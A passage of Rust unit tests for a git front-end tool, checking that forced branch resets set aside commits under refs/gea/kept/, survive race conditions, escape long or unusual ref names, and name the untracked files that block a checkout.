        let hook = repo.path().join(".git/hooks/post-checkout");
        #[cfg(unix)]
        gea_testenv::write_program(&hook, "#!/bin/sh\nexit 1\n");
        #[cfg(not(unix))]
        std::fs::write(&hook, "#!/bin/sh\nexit 1\n").unwrap();
        let git = GitCli::in_dir(repo.path());
        let kept = set_aside(&git, "topic", &topic, &main).unwrap();
        let to = Checkout::new_branch("topic").from_point(&main).forced(true);
        let reset = reset_checked_out(&git, "topic", &topic, &to).result;
        kept.settle(&git, reset).expect_err("the hook failed");
        assert_eq!(sh_in(repo.path(), &["rev-parse", "refs/heads/topic"]), main, "moved");
        assert_eq!(sh_in(repo.path(), &["rev-parse", "refs/gea/kept/topic"]), topic, "kept");
    }

    /// A real git that makes a commit on the checked-out branch just before running a
    /// `checkout`: a commit made between the reset's check of HEAD and the checkout itself.
    struct CommitsFirst(
        gitea_core::context::git::GitCli,
        std::path::PathBuf,
        &'static [&'static str],
    );

    /// What [`CommitsFirst`] runs: a commit on top.
    const ON_TOP: &[&str] = &["commit", "-q", "--allow-empty", "-m", "in the window"];

    impl GitCtx for CommitsFirst {
        fn exec(
            &self,
            argv: &[std::ffi::OsString],
            io: gitea_core::context::git::GitIo,
        ) -> Result<gitea_core::context::git::GitOutput> {
            if argv.first().is_some_and(|a| a == "checkout") {
                sh_in(&self.1, self.2);
            }
            self.0.exec(argv, io)
        }
        fn git_dir(&self) -> Result<Option<std::path::PathBuf>> {
            self.0.git_dir()
        }
        fn remotes(&self) -> Result<Vec<gitea_core::context::git::Remote>> {
            self.0.remotes()
        }
        fn config_get(&self, key: &str) -> Result<Option<String>> {
            self.0.config_get(key)
        }
        fn config_get_regexp(&self, pattern: &str) -> Result<Vec<(String, String)>> {
            self.0.config_get_regexp(pattern)
        }
        fn config_set_local(&self, key: &str, value: &str) -> Result<()> {
            self.0.config_set_local(key, value)
        }
        fn config_unset_local(&self, key: &str) -> Result<()> {
            self.0.config_unset_local(key)
        }
        fn current_branch(&self) -> Result<Option<String>> {
            self.0.current_branch()
        }
        fn remote_head(&self, remote: &str) -> Result<Option<String>> {
            self.0.remote_head(remote)
        }
    }

    /// Resets `topic` (checked out, one ahead of `main`) to `main` with `git`, the reset and
    /// its settling as `pr checkout -f` and `repo sync -f` do them.
    fn reset_topic(git: &dyn GitCtx, main: &str, topic: &str) {
        use gitea_core::context::git::Checkout;
        let kept = set_aside(git, "topic", topic, main).unwrap();
        let to = Checkout::new_branch("topic").from_point(main).forced(true);
        let done = reset_checked_out(git, "topic", topic, &to);
        kept.settle_checked_out(git, "topic", topic, main, done).expect("reset");
    }

    /// Bug this prevents: a commit made in the moment between the reset's check of HEAD and
    /// the checkout reset away with no ref to it, the kept ref (if any) still at the tip read
    /// before. The kept ref moves to what the checkout moved the branch from, and one is made
    /// when the old tip needed none.
    #[test]
    fn a_commit_made_just_before_the_checkout_is_kept() {
        use gitea_core::context::git::GitCli;
        let (repo, main, topic) = topic_ahead();
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        reset_topic(
            &CommitsFirst(GitCli::in_dir(repo.path()), repo.path().into(), ON_TOP),
            &main,
            &topic,
        );
        assert_eq!(sh(&["rev-parse", "refs/heads/topic"]), main, "reset");
        let window = sh(&["rev-parse", "refs/gea/kept/topic"]);
        assert_eq!(sh(&["log", "-1", "--format=%s", &window]), "in the window");
        assert_eq!(sh(&["rev-parse", &format!("{window}~1")]), topic, "on the old tip");

        // The old tip held elsewhere (a tag), so nothing was set aside: one is made for it.
        let (repo, main, topic) = topic_ahead();
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        sh(&["tag", "held", &topic]);
        reset_topic(
            &CommitsFirst(GitCli::in_dir(repo.path()), repo.path().into(), ON_TOP),
            &main,
            &topic,
        );
        let window = sh(&["rev-parse", "refs/gea/kept/topic"]);
        assert_eq!(sh(&["log", "-1", "--format=%s", &window]), "in the window");

        // No reflog to say: the old tip is all there is to go on, and is what is kept.
        let (repo, main, topic) = topic_ahead();
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        sh(&["config", "core.logAllRefUpdates", "false"]);
        std::fs::remove_dir_all(repo.path().join(".git/logs")).unwrap();
        reset_topic(&GitCli::in_dir(repo.path()), &main, &topic);
        assert_eq!(sh(&["rev-parse", "refs/gea/kept/topic"]), topic);

        // Bug this prevents: the tip amended in the window, so what the checkout moved the
        // branch from does not descend from the tip read before, dropped without a word. It
        // is set aside beside the old one, and both are named.
        const AMEND: &[&str] = &["commit", "-q", "--amend", "--allow-empty", "-m", "amended"];
        let (repo, main, topic) = topic_ahead();
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        let said = crate::cmd::support::testing::warnings(|| {
            let git = CommitsFirst(GitCli::in_dir(repo.path()), repo.path().into(), AMEND);
            reset_topic(&git, &main, &topic);
        });
        assert_eq!(sh(&["rev-parse", "refs/gea/kept/topic"]), topic, "the old tip, kept");
        let amended = sh(&["rev-parse", "refs/gea/kept/topic@2"]);
        assert_eq!(sh(&["log", "-1", "--format=%s", &amended]), "amended");
        assert_eq!(said.len(), 2, "{said:?}");
        assert!(
            said[1].contains(&amended) && said[1].contains("refs/gea/kept/topic@2"),
            "{said:?}"
        );
    }

    /// Bug this prevents: a reset git reported as failed after the branch moved (a
    /// `post-checkout` hook that exits 1), with a commit made just before the checkout: only the
    /// tip read before was kept, and the commit made in between lost. It is kept, and named.
    #[test]
    fn a_window_commit_is_kept_when_the_reset_fails_after_moving() {
        use gitea_core::context::git::{Checkout, GitCli};
        let (repo, main, topic) = topic_ahead();
        let hook = repo.path().join(".git/hooks/post-checkout");
        #[cfg(unix)]
        gea_testenv::write_program(&hook, "#!/bin/sh\nexit 1\n");
        #[cfg(not(unix))]
        std::fs::write(&hook, "#!/bin/sh\nexit 1\n").unwrap();
        let git = CommitsFirst(GitCli::in_dir(repo.path()), repo.path().into(), ON_TOP);
        let said = crate::cmd::support::testing::warnings(|| {
            let kept = set_aside(&git, "topic", &topic, &main).unwrap();
            let to = Checkout::new_branch("topic").from_point(&main).forced(true);
            let done = reset_checked_out(&git, "topic", &topic, &to);
            kept.settle_checked_out(&git, "topic", &topic, &main, done).expect_err("the hook");
        });
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        assert_eq!(sh(&["rev-parse", "refs/heads/topic"]), main, "moved");
        let window = sh(&["rev-parse", "refs/gea/kept/topic"]);
        assert_eq!(sh(&["log", "-1", "--format=%s", &window]), "in the window");
        assert!(said.iter().any(|w| w.contains(&window)), "{said:?}");
    }

    /// [`CommitsFirst`], answering every `git log` after the checkout with `then`.
    struct ThenLog(
        CommitsFirst,
        std::cell::Cell<bool>,
        fn() -> Result<gitea_core::context::git::GitOutput>,
    );

    impl GitCtx for ThenLog {
        fn exec(
            &self,
            argv: &[std::ffi::OsString],
            io: gitea_core::context::git::GitIo,
        ) -> Result<gitea_core::context::git::GitOutput> {
            if self.1.get() && argv.first().is_some_and(|a| a == "log") {
                return (self.2)();
            }
            let out = self.0.exec(argv, io);
            if argv.first().is_some_and(|a| a == "checkout") {
                self.1.set(true);
            }
            out
        }
        fn git_dir(&self) -> Result<Option<std::path::PathBuf>> {
            self.0.git_dir()
        }
        fn remotes(&self) -> Result<Vec<gitea_core::context::git::Remote>> {
            self.0.remotes()
        }
        fn config_get(&self, key: &str) -> Result<Option<String>> {
            self.0.config_get(key)
        }
        fn config_get_regexp(&self, pattern: &str) -> Result<Vec<(String, String)>> {
            self.0.config_get_regexp(pattern)
        }
        fn config_set_local(&self, key: &str, value: &str) -> Result<()> {
            self.0.config_set_local(key, value)
        }
        fn config_unset_local(&self, key: &str) -> Result<()> {
            self.0.config_unset_local(key)
        }
        fn current_branch(&self) -> Result<Option<String>> {
            self.0.current_branch()
        }
        fn remote_head(&self, remote: &str) -> Result<Option<String>> {
            self.0.remote_head(remote)
        }
    }

    /// Bug this prevents: Ctrl-C while the commit made in the window was being kept taken for
    /// a failure to keep it (exit 0, a note), and that commit's count said short when what it
    /// alone has could not be read. Ctrl-C is the error (exit 130), with what is kept said; an
    /// unread count is said as unknown.
    #[test]
    fn keeping_the_window_commit_is_cancelled_or_counted_as_unknown() {
        use gitea_core::context::git::{Checkout, GitCli};
        let run = |then: fn() -> Result<gitea_core::context::git::GitOutput>| {
            let (repo, main, topic) = topic_ahead();
            let inner = CommitsFirst(GitCli::in_dir(repo.path()), repo.path().into(), ON_TOP);
            let git = ThenLog(inner, std::cell::Cell::new(false), then);
            let mut out = None;
            let said = crate::cmd::support::testing::warnings(|| {
                let kept = set_aside(&git, "topic", &topic, &main).unwrap();
                let to = Checkout::new_branch("topic").from_point(&main).forced(true);
                let done = reset_checked_out(&git, "topic", &topic, &to);
                out = Some(kept.settle_checked_out(&git, "topic", &topic, &main, done));
            });
            (out.expect("ran"), said, repo)
        };
        let (out, said, _repo) =
            run(|| Err(gitea_core::Error::new(gitea_core::ErrorKind::Cancelled)));
        assert_eq!(out.unwrap_err().exit_code(), 130);
        assert!(said.iter().any(|w| w.contains("set aside")), "what is kept is said: {said:?}");
        let (out, said, _repo) =
            run(|| Ok(gitea_core::context::git::GitOutput::failure(128, "fatal: boom")));
        out.expect("reset");
        assert!(said.iter().any(|w| w.contains("an unknown number of commit(s)")), "{said:?}");
    }

    /// Bug this prevents: a reset refused before its checkout ran (the branch amended twice
    /// meanwhile), read as one that moved the branch, so what its reflog says it was at before
    /// (the first amend) was set aside as if the reset had moved it from there.
    #[test]
    fn a_reset_refused_before_its_checkout_moves_nothing() {
        use gitea_core::context::git::{Checkout, GitCli};
        let (repo, main, topic) = topic_ahead();
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        let git = GitCli::in_dir(repo.path());
        let kept = set_aside(&git, "topic", &topic, &main).unwrap();
        sh(&["commit", "-q", "--amend", "--allow-empty", "-m", "first amend"]);
        sh(&["commit", "-q", "--amend", "--allow-empty", "-m", "second amend"]);
        let to = Checkout::new_branch("topic").from_point(&main).forced(true);
        let done = reset_checked_out(&git, "topic", &topic, &to);
        let e = kept.settle_checked_out(&git, "topic", &topic, &main, done).unwrap_err();
        assert!(e.to_string().contains("moved while this ran"), "{e}");
        let kept = sh(&["for-each-ref", "--format=%(refname)", "refs/gea/kept/"]);
        assert!(!kept.contains("@2"), "nothing set aside for a reset that never ran: {kept}");
    }

    /// Bug this prevents: a reset refused because the branch moved meanwhile (a commit on top)
    /// leaving a kept ref and a note that commits were set aside, though the branch holds them
    /// still. It goes quietly.
    #[test]
    fn a_reset_refused_for_a_moved_branch_keeps_nothing() {
        use gitea_core::context::git::{Checkout, GitCli};
        let (repo, main, topic) = topic_ahead();
        let git = GitCli::in_dir(repo.path());
        let kept = set_aside(&git, "topic", &topic, &main).unwrap();
        sh_in(repo.path(), &["commit", "-q", "--allow-empty", "-m", "meanwhile"]);
        let to = Checkout::new_branch("topic").from_point(&main).forced(true);
        kept.settle(&git, reset_checked_out(&git, "topic", &topic, &to).result).expect_err("moved");
        assert_eq!(sh_in(repo.path(), &["for-each-ref", "refs/gea/kept/"]), "");
    }

    /// Bug this prevents: a name refused for good (a ref where the name's directory would go,
    /// `'refs/gea/kept' exists; cannot create`) taken for one taken by another tip, and every
    /// name tried. Only `reference already exists` and a lock's `File exists` are.
    #[test]
    fn only_a_taken_name_is_tried_again() {
        let failed = |stderr: &str| {
            gitea_core::Error::new(gitea_core::ErrorKind::GitFailed {
                command: "git update-ref".into(),
                stderr: stderr.into(),
                status: Some(128),
            })
        };
        assert!(taken(&failed(
            "fatal: update_ref failed for ref 'refs/gea/kept/x': cannot lock ref \
             'refs/gea/kept/x': reference already exists"
        )));
        assert!(taken(&failed(
            "fatal: cannot lock ref 'refs/gea/kept/x': Unable to create \
             '/r/.git/refs/gea/kept/x.lock': File exists."
        )));
        assert!(!taken(&failed(
            "fatal: cannot lock ref 'refs/gea/kept/x': 'refs/gea/kept' exists; cannot create \
             'refs/gea/kept/x'"
        )));
    }

    /// Bug this prevents: the reset of a checked-out branch done from an `old` read earlier,
    /// though the branch had moved since (a commit made meanwhile), losing that commit. Refused.
    #[test]
    fn a_checked_out_branch_that_moved_is_not_reset() {
        use gitea_core::context::git::{Checkout, GitCli};
        let (repo, main, topic) = topic_ahead();
        sh_in(repo.path(), &["commit", "-q", "--allow-empty", "-m", "meanwhile"]);
        let now = sh_in(repo.path(), &["rev-parse", "HEAD"]);
        let git = GitCli::in_dir(repo.path());
        let to = Checkout::new_branch("topic").from_point(&main).forced(true);
        let e = reset_checked_out(&git, "topic", &topic, &to).result.expect_err("moved");
        assert!(e.to_string().contains("moved"), "{e}");
        assert_eq!(sh_in(repo.path(), &["rev-parse", "refs/heads/topic"]), now);
    }

    /// Bug this prevents: a dry run's preview ending at the kept ref's `update-ref`, never
    /// showing the reset it is for. The set-aside is described, and the reset previewed.
    #[test]
    fn a_dry_run_previews_the_reset_after_the_set_aside() {
        use gitea_core::context::git::{Checkout, GitCli};
        use gitea_core::dry_run::{DryRunGit, DryRunLog};
        let (repo, main, topic) = topic_ahead();
        let log = DryRunLog::new();
        let git = DryRunGit::new(GitCli::in_dir(repo.path()), log.clone(), None);
        let kept = set_aside(&git, "topic", &topic, &main).expect("described, not written");
        let to = Checkout::new_branch("topic").from_point(&main).forced(true);
        let e =
            kept.settle(&git, reset_checked_out(&git, "topic", &topic, &to).result).unwrap_err();
        assert!(gitea_core::dry_run::withheld(&e), "{e:?}");
        let previewed: Vec<String> = log.entries().iter().map(ToString::to_string).collect();
        assert_eq!(previewed.len(), 2, "{previewed:?}");
        assert!(previewed[0].contains("update-ref refs/gea/kept/topic"), "{previewed:?}");
        assert!(previewed[1].contains("checkout"), "{previewed:?}");
        let kept = sh_in(repo.path(), &["for-each-ref", "refs/gea/kept/"]);
        assert_eq!(kept, "", "nothing written");
    }

    /// Bug this prevents: a long nested branch escaped into one leaf past the 255-byte limit on
    /// a file name, so every name failed and the forced reset was refused. The leaf is capped,
    /// never mid-escape or mid-character, with a hash of the whole name after it.
    #[test]
    fn a_long_branch_is_kept_under_a_capped_name() {
        use gitea_core::context::git::GitCli;
        let long = format!("{}end", "seg/".repeat(75));
        assert!(long.len() >= 300);
        let leaf = |n| kept_name(&long, n).trim_start_matches("refs/gea/kept/").to_owned();
        assert!(leaf(1).len() <= 200 && leaf(7).len() <= 200, "{}", leaf(1));
        assert!(leaf(1).contains("%7E") && leaf(7).ends_with("@7"), "{}", leaf(7));
        assert_ne!(leaf(1), kept_name(&format!("{}other", "seg/".repeat(75)), 1));
        // Cut where an escape or a character would be split: before it.
        for pad in 0..4 {
            let name = format!("{}{}/{}", "x".repeat(170 + pad), "é".repeat(10), "y".repeat(40));
            let leaf = kept_name(&name, 1);
            let cut = leaf.trim_start_matches("refs/gea/kept/").split("%7E").next().unwrap();
            let tail = &cut.as_bytes()[cut.len() - 2..];
            assert!(!tail.contains(&b'%'), "{cut}");
        }
        let repo = tempfile::tempdir().expect("a scratch directory");
        let root = repo.path();
        let sh = |args: &[&str]| -> String {
            let mut git = gea_testenv::git();
            gitea_core::context::git::find_repository_from_dir(git.current_dir(root));
            let out = git
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .args(["-c", "user.name=t", "-c", "user.email=t@example.org"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
            String::from_utf8_lossy(&out.stdout).trim().to_owned()
        };
        sh(&["init", "-q", "-b", "main"]);
        sh(&["commit", "-q", "--allow-empty", "-m", "base"]);
        let main = sh(&["rev-parse", "HEAD"]);
        sh(&["checkout", "-q", "-b", &long]);
        sh(&["commit", "-q", "--allow-empty", "-m", "only here"]);
        let tip = sh(&["rev-parse", "HEAD"]);
        sh(&["checkout", "-q", "main"]);
        let git = GitCli::in_dir(root);
        set_aside(&git, &long, &tip, &main).expect("kept").settle(&git, Ok(())).unwrap();
        assert_eq!(sh(&["rev-parse", &kept_name(&long, 1)]), tip);
    }

    /// Bug this prevents: a branch named `x@2` kept under the very name `x`'s second set-aside
    /// takes. `@` is escaped (`%40`), so only a suffix has one.
    #[test]
    fn a_branch_with_an_at_sign_never_takes_a_suffixed_name() {
        assert_eq!(kept_name("x@2", 1), "refs/gea/kept/x%402");
        assert_eq!(kept_name("x", 2), "refs/gea/kept/x@2");
        assert_eq!(kept_name("a%40/b@c", 3), "refs/gea/kept/a%2540%2Fb%40c@3");
    }

    /// Bug this prevents: kept refs named after the branch path by path, so `feature` kept
    /// first left `feature/x` nowhere to go (git keeps no ref under another), and the forced
    /// reset failed; and a second set-aside of `feature` named `feature-2`, a name another
    /// branch's has. Each is one path component (`/` as `%2F`), with `@2`, `@3`… after it.
    #[test]
    fn kept_refs_never_collide() {
        use gitea_core::context::git::GitCli;
        let repo = tempfile::tempdir().expect("a scratch directory");
        let root = repo.path();
        let sh = |args: &[&str]| -> String {
            let mut git = gea_testenv::git();
            gitea_core::context::git::find_repository_from_dir(git.current_dir(root));
            let out = git
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .args(["-c", "user.name=t", "-c", "user.email=t@example.org"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
            String::from_utf8_lossy(&out.stdout).trim().to_owned()
        };
        let git = GitCli::in_dir(root);
        sh(&["init", "-q", "-b", "main"]);
        sh(&["commit", "-q", "--allow-empty", "-m", "base"]);
        let main = sh(&["rev-parse", "HEAD"]);
        let commit_on = |branch: &str, message: &str| {
            sh(&["checkout", "-q", "-B", branch, &main]);
            sh(&["commit", "-q", "--allow-empty", "-m", message]);
            let tip = sh(&["rev-parse", "HEAD"]);
            sh(&["checkout", "-q", "main"]);
            tip
        };
        let kept = || sh(&["for-each-ref", "--format=%(refname) %(objectname)", KEPT]);
        let first = commit_on("feature", "feature's");
        set_aside(&git, "feature", &first, &main).unwrap().settle(&git, Ok(())).unwrap();
        sh(&["branch", "-q", "-D", "feature"]);
        let slashed = commit_on("feature/x", "feature/x's");
        set_aside(&git, "feature/x", &slashed, &main).unwrap().settle(&git, Ok(())).unwrap();
        sh(&["branch", "-q", "-D", "feature/x"]);
        let other = commit_on("feature-2", "another branch's");
        set_aside(&git, "feature-2", &other, &main).unwrap().settle(&git, Ok(())).unwrap();
        let second = commit_on("feature", "feature's, again");
        set_aside(&git, "feature", &second, &main).unwrap().settle(&git, Ok(())).unwrap();
        assert_eq!(
            kept(),
            format!(
                "refs/gea/kept/feature {first}\nrefs/gea/kept/feature%2Fx {slashed}\n\
                 refs/gea/kept/feature-2 {other}\nrefs/gea/kept/feature@2 {second}"
            )
        );
        // Bug this prevents: commits a kept ref holds already set aside again, under a new
        // name, at every forced reset. Held there, they are not lost.
        let before = kept();
        sh(&["update-ref", "refs/heads/feature", &second]);
        set_aside(&git, "feature", &second, &main).unwrap().settle(&git, Ok(())).unwrap();
        assert_eq!(kept(), before);
        // And `pr clean` says how many there are, and how to drop them.
        let said = kept_refs_note(&git).expect("four kept");
        assert!(said.contains("4 branch tip(s)") && said.contains("refs/gea/kept/"), "{said}");
        assert!(said.contains("git for-each-ref refs/gea/kept/"), "{said}");
        assert!(said.contains("git update-ref -d"), "{said}");
        for name in sh(&["for-each-ref", "--format=%(refname)", KEPT]).lines() {
            sh(&["update-ref", "-d", name]);
        }
        assert_eq!(kept_refs_note(&git), None);
    }

    /// Bug this prevents: a ref force-pushed between `ls-remote` and the fetch, so the id gea
    /// went on to merge, reset to or cherry-pick onto was one the clone never received. The
    /// commit is checked after the fetch; one that is missing is asked for again and fetched
    /// again, a bounded number of times, then refused saying it moved.
    #[test]
    fn a_ref_that_moves_under_the_fetch_is_asked_for_again() {
        use gitea_core::context::git::FakeGit;
        let raced = FakeGit::repo()
            .with_advertised("refs/heads/main", "gone")
            .with_advertised("refs/heads/main", "new")
            .with_rev("new^{commit}");
        assert_eq!(
            fetch_ref_commit(&raced, "origin", "refs/heads/main", true).unwrap(),
            RemoteCommit::At("new".to_owned())
        );
        let lines = raced.command_lines();
        assert_eq!(lines.iter().filter(|l| l.starts_with("ls-remote")).count(), 2, "{lines:?}");
        assert_eq!(lines.iter().filter(|l| l.starts_with("fetch")).count(), 2, "{lines:?}");

        let lost = FakeGit::repo().with_advertised("refs/heads/main", "never-here");
        let moving = fetch_ref_commit(&lost, "origin", "refs/heads/main", true).unwrap();
        assert_eq!(moving, RemoteCommit::Moving);
        let e = moving.found("origin", "refs/heads/main").unwrap_err();
        assert!(e.to_string().contains("moved"), "{e}");
        let fetches = lost.command_lines().iter().filter(|l| l.starts_with("fetch")).count();
        assert_eq!(fetches, FETCH_ATTEMPTS, "bounded");

        let none = FakeGit::repo();
        assert_eq!(
            fetch_ref_commit(&none, "origin", "refs/heads/main", true).unwrap(),
            RemoteCommit::NoRef
        );
        assert!(!none.command_lines().iter().any(|l| l.starts_with("fetch")), "nothing to fetch");
    }

    /// Bug this prevents: a fast-forward git refused for some other reason (an `index.lock`
    /// left behind, say) on a branch that only lags and has a clean tree, reported as a
    /// divergence ("it has commits … does not"). Only a branch that does not lag is diverged;
    /// otherwise git's own failure comes through as it was.
    #[test]
    fn a_lagging_clean_branch_git_would_not_move_is_gits_failure() {
        use gitea_core::context::git::FakeGit;
        let git = FakeGit::repo()
            .with_branch("main")
            .with_ancestor("refs/heads/main", "tip")
            .with_diverged_branch();
        let e = fast_forward_to(&git, "main", "tip").expect_err("git's failure");
        let said = format!("{e:?}");
        assert!(said.contains("Not possible to fast-forward"), "{said}");
        let diverged = FakeGit::repo().with_branch("main").with_diverged_branch();
        assert_eq!(fast_forward_to(&diverged, "main", "tip").unwrap(), Forwarded::Diverged);
        let dirty = FakeGit::repo()
            .with_branch("main")
            .with_ancestor("refs/heads/main", "tip")
            .with_status(" M a\n")
            .with_diverged_branch();
        assert_eq!(fast_forward_to(&dirty, "main", "tip").unwrap(), Forwarded::Uncommitted);
    }

    /// Bug this prevents: switching branches refused because a directory holding untracked
    /// files would become a file ("would lose untracked files in them"), said in git's words
    /// with only the directory named. The files are named, as files the move would remove.
    #[test]
    fn untracked_files_in_a_directory_git_would_replace_are_named() {
        use gitea_core::context::git::{Checkout, GitCli};
        let repo = tempfile::tempdir().expect("a scratch directory");
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        sh(&["init", "-q", "-b", "main"]);
        std::fs::write(repo.path().join("a"), "a file\n").unwrap();
        sh(&["add", "a"]);
        sh(&["commit", "-q", "-m", "a is a file"]);
        sh(&["checkout", "-q", "-b", "topic"]);
        sh(&["rm", "-q", "a"]);
        std::fs::create_dir(repo.path().join("a")).unwrap();
        std::fs::write(repo.path().join("a/tracked"), "x\n").unwrap();
        sh(&["add", "a/tracked"]);
        sh(&["commit", "-q", "-m", "a is a directory"]);
        std::fs::write(repo.path().join("a/notes.md"), "mine\n").unwrap();
        // Bug this prevents: an ignored file there left out, though gea's checkouts run with
        // `--no-overwrite-ignore`, so git keeps it from being lost too. It is named.
        std::fs::write(repo.path().join(".git/info/exclude"), "*.log\n").unwrap();
        std::fs::write(repo.path().join("a/build.log"), "noise\n").unwrap();
        let git = GitCli::in_dir(repo.path());
        let e = git.checkout(&Checkout::Rev("main".into())).expect_err("refused");
        assert_eq!(Blocked::of(&e), None, "git's words name only the directory");
        let blocked = Blocked::of_in(&git, &e).unwrap().expect("named");
        let lose = vec!["a/build.log".to_owned(), "a/notes.md".to_owned()];
        assert_eq!(blocked, Blocked { lose, ..Blocked::default() });
        let said = blocked.said();
        assert!(
            said.contains(
                "remove 2 untracked or ignored files you have locally: a/build.log, a/notes.md"
            ),
            "{said}"
        );
        // Bug this prevents: `pr checkout`, a forced reset and a fast-forward, refused the same
        // way, saying git's words alone. Each names the files.
        let said = in_the_way(&git, git.checkout(&Checkout::Rev("main".into())), "checkout")
            .unwrap_err()
            .to_string();
        assert!(
            said.contains("untracked or ignored files you have locally: a/build.log"),
            "{said}"
        );
    }

    /// Bug this prevents: a directory git would replace holding a build's worth of ignored files
    /// (a hundred thousand), each compared with every one kept before it and all of them kept,
    /// for a message that names five. The first five are kept and the rest counted, at once.
    #[test]
    fn a_directory_of_many_files_is_counted_not_kept() {
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout main".to_owned(),
            stderr: "error: Updating the following directories would lose untracked files in \
                     them:\n\ta\n\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let many = ListsWith(gitea_core::context::git::FakeGit::repo(), || {
            let listed: String = (0..100_000).map(|i| format!("a/build/{i}.o\0")).collect();
            Ok(gitea_core::context::git::GitOutput::success().with_stdout(listed))
        });
        let started = std::time::Instant::now();
        let blocked = Blocked::of_in(&many, &err).unwrap().expect("named");
        assert!(
            started.elapsed() < std::time::Duration::from_millis(500),
            "{:?}",
            started.elapsed()
        );
        assert_eq!((blocked.lose.len(), blocked.lose_more), (5, 99_995));
        let said = blocked.said();
        assert!(said.starts_with("remove 100000 untracked or ignored files"), "{said}");
        assert!(said.ends_with("a/build/4.o, and 99995 more"), "{said}");
    }

    /// Bug this prevents: a file in a directory git would replace whose name ends in a space
    /// named without it (the listing was trimmed), so moving it aside by that name failed.
    #[test]
    fn a_name_ending_in_a_space_is_named_whole() {
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout main".to_owned(),
            stderr: "error: Updating the following directories would lose untracked files in \
                     them:\n\ta\n\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let spaced = ListsWith(gitea_core::context::git::FakeGit::repo(), || {
            Ok(gitea_core::context::git::GitOutput::success().with_stdout("a/notes \0".to_owned()))
        });
        let blocked = Blocked::of_in(&spaced, &err).unwrap().expect("named");
        assert_eq!(blocked.lose, ["a/notes "]);
    }

    /// `git` answering `ls-files` with `out`, and every other command as [`FakeGit`] does.
    struct ListsWith(
        gitea_core::context::git::FakeGit,
        fn() -> Result<gitea_core::context::git::GitOutput>,
    );

    impl GitCtx for ListsWith {
        fn exec(
            &self,
            argv: &[std::ffi::OsString],
            io: gitea_core::context::git::GitIo,
        ) -> Result<gitea_core::context::git::GitOutput> {
            if argv.first().is_some_and(|a| a == "ls-files") {
                return (self.1)();
            }
            self.0.exec(argv, io)
        }
        fn git_dir(&self) -> Result<Option<std::path::PathBuf>> {
            self.0.git_dir()
        }
        fn remotes(&self) -> Result<Vec<gitea_core::context::git::Remote>> {
            self.0.remotes()
        }
        fn config_get(&self, key: &str) -> Result<Option<String>> {
            self.0.config_get(key)
        }
        fn config_get_regexp(&self, pattern: &str) -> Result<Vec<(String, String)>> {
            self.0.config_get_regexp(pattern)
        }
        fn config_set_local(&self, key: &str, value: &str) -> Result<()> {
            self.0.config_set_local(key, value)
        }
        fn config_unset_local(&self, key: &str) -> Result<()> {
            self.0.config_unset_local(key)
        }
        fn current_branch(&self) -> Result<Option<String>> {
            self.0.current_branch()
        }
        fn remote_head(&self, remote: &str) -> Result<Option<String>> {
            self.0.remote_head(remote)
        }
    }

    /// Bug this prevents: Ctrl-C while the files in a directory git would replace were listed
    /// taken for a listing that failed, and the refusal said instead (exit 2, not 130); and a
    /// listing that failed said as "1 untracked file", the directory. Ctrl-C is the error; the
    /// directory is said as one.
    #[test]
    fn listing_a_directory_git_would_replace_is_cancelled_or_said_as_a_directory() {
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout main".to_owned(),
            stderr: "error: Updating the following directories would lose untracked files in \
                     them:\n\ta\n\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let cancelled = ListsWith(gitea_core::context::git::FakeGit::repo(), || {
            Err(gitea_core::Error::new(gitea_core::ErrorKind::Cancelled))
        });
        let e = Blocked::of_in(&cancelled, &err).unwrap_err();
        assert_eq!(e.exit_code(), 130, "{e:?}");
        let failed = ListsWith(gitea_core::context::git::FakeGit::repo(), || {
            Ok(gitea_core::context::git::GitOutput::failure(128, "fatal: boom"))
        });
        let blocked = Blocked::of_in(&failed, &err).unwrap().expect("the directory");
        assert_eq!(blocked.said(), "remove the files you have locally in a/");
        assert_eq!(blocked.them(), "them");
    }

    /// Bug this prevents: git refusing over a file it would overwrite and a directory whose
    /// untracked files it would lose, at once, said with the first alone. Both are named.
    #[test]
    fn files_in_the_way_and_a_directory_git_would_replace_are_named_together() {
        let repo = tempfile::tempdir().expect("a scratch directory");
        sh_in(repo.path(), &["init", "-q", "-b", "main"]);
        std::fs::create_dir(repo.path().join("d")).unwrap();
        std::fs::write(repo.path().join("d/mine.md"), "mine\n").unwrap();
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout main".to_owned(),
            stderr: "error: The following untracked working tree files would be overwritten by \
                     checkout:\n\tlocal.toml\nPlease move or remove them before you switch \
                     branches.\nerror: Updating the following directories would lose untracked \
                     files in them:\n\td\n\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let git = gitea_core::context::git::GitCli::in_dir(repo.path());
        let blocked = Blocked::of_in(&git, &err).unwrap().expect("named");
        let (overwrite, lose) = (vec!["local.toml".to_owned()], vec!["d/mine.md".to_owned()]);
        assert_eq!(blocked, Blocked { overwrite, lose, ..Blocked::default() });
    }

    /// Files git would remove are said as removed, not as overwritten.
    #[test]
    fn files_git_would_remove_are_said_as_removed() {
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout x".to_owned(),
            stderr: "error: The following untracked working tree files would be removed by \
                     checkout:\n\told/file\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let e = in_the_way::<()>(&gitea_core::context::git::FakeGit::repo(), Err(err), "checkout")
            .unwrap_err();
        let said = e.to_string();
        assert!(
